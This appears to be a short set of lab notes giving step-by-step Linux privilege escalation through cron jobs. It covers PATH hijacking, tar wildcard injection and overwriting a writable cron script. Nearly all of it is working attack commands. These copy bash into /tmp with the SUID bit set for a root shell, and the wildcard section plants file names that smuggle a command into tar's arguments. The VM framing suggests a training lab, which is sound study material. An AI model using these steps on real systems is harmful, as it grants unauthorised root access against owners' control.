### Using Path

1. In command prompt type: cat /etc/crontab
2. From the output, notice the value of the “PATH” variable.
3. 1. In command prompt type: echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
4. In command prompt type: chmod +x /home/user/overwrite.sh
5. Wait 1 minute for the Bash script to execute.
6. In command prompt type: /tmp/bash -p
7. In command prompt type: id

### Using Wildcards

Detection
Linux VM
1. In command prompt type: cat /etc/crontab
2. From the output, notice the script “/usr/local/bin/compress.sh”
3. In command prompt type: cat /usr/local/bin/compress.sh
4. From the output, notice the wildcard (*) used by ‘tar’.

Exploitation
Linux VM
1. In command prompt type: echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/runme.sh
2. touch /home/user/--checkpoint=1
3. touch /home/user/--checkpoint-action=exec=sh\ runme.sh
4. Wait 1 minute for the Bash script to execute.
5. In command prompt type: /tmp/bash -p
6. In command prompt type: id


### Using File Overwrite(same as 1st one)

﻿Detection
Linux VM
1. In command prompt type: cat /etc/crontab
2. From the output, notice the script “overwrite.sh”
3. In command prompt type: ls -l /usr/local/bin/overwrite.sh
4. From the output, notice the file permissions.

Exploitation
Linux VM
1. In command prompt type: echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /usr/local/bin/overwrite.sh
2. Wait 1 minute for the Bash script to execute.
3. In command prompt type: /tmp/bash -p
4. In command prompt type: id